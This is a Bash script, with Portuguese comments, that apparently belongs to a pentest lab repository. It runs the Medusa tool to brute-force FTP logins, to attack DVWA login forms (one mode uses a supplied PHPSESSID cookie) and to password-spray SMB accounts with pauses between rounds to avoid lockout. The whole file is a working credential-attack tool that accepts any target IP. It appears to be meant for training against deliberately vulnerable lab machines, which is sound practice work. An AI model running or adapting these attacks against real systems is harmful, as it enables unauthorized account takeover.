#!/usr/bin/env bash
# ==============================================================================
# run_medusa_scenarios.sh - Execucao controlada dos cenarios de brute force
# Uso: ./scripts/run_medusa_scenarios.sh <TARGET_IP> <CENARIO> [PHPSESSID]
# Cenarios: ftp | dvwa-login | dvwa-brute | smb-spray | all
# ==============================================================================

set -euo pipefail

SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
REPO_ROOT="$(dirname "$SCRIPT_DIR")"
USERS_FILE="$REPO_ROOT/wordlists/users.txt"
PASS_FILE="$REPO_ROOT/wordlists/passwords.txt"
SPRAY_FILE="$REPO_ROOT/wordlists/spray_passwords.txt"

if [[ $# -lt 2 ]]; then
    echo "Uso: $0 <TARGET_IP> <ftp|dvwa-login|dvwa-brute|smb-spray|all> [PHPSESSID]"
    exit 1
fi

TARGET_IP="$1"
SCENARIO="$2"
PHPSESSID="${3:-}"

if ! command -v medusa >/dev/null 2>&1; then
    echo "[!] Erro: ferramenta 'medusa' nao encontrada no PATH."
    exit 1
fi

run_ftp() {
    echo "============================================================"
    echo "[*] Cenario 1: Forca Bruta em FTP ($TARGET_IP:21)"
    echo "============================================================"
    medusa -h "$TARGET_IP" -U "$USERS_FILE" -P "$PASS_FILE" -M ftp -t 4 -f -v 4
}

run_dvwa_login() {
    echo "============================================================"
    echo "[*] Cenario 2A: Automacao em Formulario de Login DVWA"
    echo "============================================================"
    medusa -h "$TARGET_IP" -U "$USERS_FILE" -P "$PASS_FILE" \
        -M web-form \
        -m FORM:"/dvwa/login.php" \
        -m DENY-SIGNAL:"Login failed" \
        -m FORM-DATA:"post?username=&password=&Login=Login" \
        -t 4 -f -v 4
}

run_dvwa_brute() {
    echo "============================================================"
    echo "[*] Cenario 2B: Automacao no Modulo Brute Force do DVWA (Security: Low)"
    echo "============================================================"
    if [[ -z "$PHPSESSID" ]]; then
        echo "[!] Informe o PHPSESSID como 3o argumento para testar /dvwa/vulnerabilities/brute/."
        echo "    Exemplo: $0 $TARGET_IP dvwa-brute abcdef1234567890"
        return 1
    fi

    medusa -h "$TARGET_IP" -U "$USERS_FILE" -P "$PASS_FILE" \
        -M web-form \
        -m FORM:"/dvwa/vulnerabilities/brute/" \
        -m DENY-SIGNAL:"Username and/or password incorrect" \
        -m FORM-DATA:"get?username=&password=&Login=Login" \
        -m CUSTOM-HEADER:"Cookie: PHPSESSID=${PHPSESSID}; security=low" \
        -t 4 -f -v 4
}

run_smb_spray() {
    echo "============================================================"
    echo "[*] Cenario 3: Password Spraying em SMB ($TARGET_IP:445)"
    echo "============================================================"
    while IFS= read -r password || [[ -n "$password" ]]; do
        [[ -z "$password" ]] && continue
        echo "[+] Testando senha unica em toda a lista de usuarios: '$password'"
        medusa -h "$TARGET_IP" -U "$USERS_FILE" -p "$password" -M smbnt -t 2 -v 4 || true
        # Pausa curta entre rodadas para simular spraying controlado e evitar lockout
        sleep 2
    done < "$SPRAY_FILE"
}

case "$SCENARIO" in
    ftp)
        run_ftp
        ;;
    dvwa-login)
        run_dvwa_login
        ;;
    dvwa-brute)
        run_dvwa_brute
        ;;
    smb-spray)
        run_smb_spray
        ;;
    all)
        run_ftp
        run_dvwa_login
        run_smb_spray
        ;;
    *)
        echo "[!] Cenario invalido: $SCENARIO"
        exit 1
        ;;
esac
